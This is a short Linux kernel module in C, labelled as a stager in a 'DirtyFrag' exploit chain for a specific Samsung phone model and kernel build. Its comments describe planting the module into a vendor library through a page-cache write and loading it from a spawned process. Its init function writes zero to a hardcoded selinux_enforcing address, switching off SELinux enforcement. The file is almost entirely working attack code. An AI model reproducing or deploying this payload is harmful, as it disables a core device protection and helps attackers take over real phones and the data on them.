// SPDX-License-Identifier: GPL-2.0
/* df_self_v4b (GXDH carrier stager): raw selinux_enforcing store only.
 *
 * Role in the DirtyFrag chain on SM-G998B/GXDH (5.4.242-28575149): this is
 * the module image the app writes into the vendor .so carrier (page-cache
 * write) BEFORE triggering the stage. The stage's grandchild insmods the
 * carrier with no parameters; this module must therefore load clean and
 * unload-free (it never touches file I/O from init - that panics on this
 * kernel; see df_self_v4c_store history).
 *
 * Import-free (module_layout only): no kallsyms/symbol-CRC surface, so the
 * mixed-image insmod needs only a matching vermagic. The selinux_enforcing
 * store is transient on GXDH (RKP restores it) - it is kept because this
 * exact image is the device-proven carrier payload.
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/types.h>

/* GXDH vmlinux: selinux_enforcing @ 0xffffffc011f68538 (KASLR slide 0). */
#define DFS_SELINUX_ENF_ADDR    0xffffffc011f68538UL

static int __init v4b_init(void)
{
	*(volatile unsigned char *)DFS_SELINUX_ENF_ADDR = 0;
	__asm__ volatile("dsb sy" ::: "memory");
	return 0;
}

static void __exit v4b_exit(void)
{
}

module_init(v4b_init);
module_exit(v4b_exit);

MODULE_LICENSE("GPL");
MODULE_AUTHOR("dfroot-s21 GXDH port");
MODULE_DESCRIPTION("DirtyFrag GXDH carrier stager: selinux_enforcing raw write only");
